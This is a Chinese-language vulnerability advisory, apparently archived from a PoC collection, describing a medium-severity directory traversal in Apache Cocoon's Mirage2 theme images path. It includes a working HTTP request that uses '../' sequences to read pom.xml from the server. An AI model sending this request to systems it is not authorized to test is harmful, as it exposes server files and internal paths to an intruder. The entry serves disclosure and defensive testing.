---
title: Apache Cocoon /xmlui/themes/Mirage2 目录遍历漏洞
cve: ''
severity: 中危
type: 目录遍历
vendor: apache
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/dCGkpQ0FwVLIo0YhaNHQuRdS0X1sVSQuIEIX3tKAXzEj-U9UY_-gwto2zWDrbli1Y0BmGJ1QnR6LsUpI-HVJOCcvJwfw8yINm7Vg3Gi08Q
references:
- https://gobysec.net/updates#
---

# Apache Cocoon /xmlui/themes/Mirage2 目录遍历漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dCGkpQ0FwVLIo0YhaNHQuRdS0X1sVSQuIEIX3tKAXzEj-U9UY_-gwto2zWDrbli1Y0BmGJ1QnR6LsUpI-HVJOCcvJwfw8yINm7Vg3Gi08Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：目录遍历
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

Apache Cocoon 是基于 Java 的 Web 开发框架，提供 XML 发布与内容聚合能力，常用于 XML/发布型站点（如 DSpace 的门户前端）。其静态资源映射对图片目录的路径跳转缺乏有效校验，未认证攻击者可构造跨目录路径读取服务器上的 package-lock.json 等文件，泄露项目依赖结构与内部路径信息，造成信息泄露。

## PoC

```http
GET /xmlui/themes/Mirage2/images/UCrea/pc/../../../../../../../pom.xml HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_apache-cocoon-xmlui-themes-mirage2-目录遍历漏洞.http`](../../pocs/2026/2026_apache-cocoon-xmlui-themes-mirage2-目录遍历漏洞.http)


## 参考链接

- https://gobysec.net/updates#
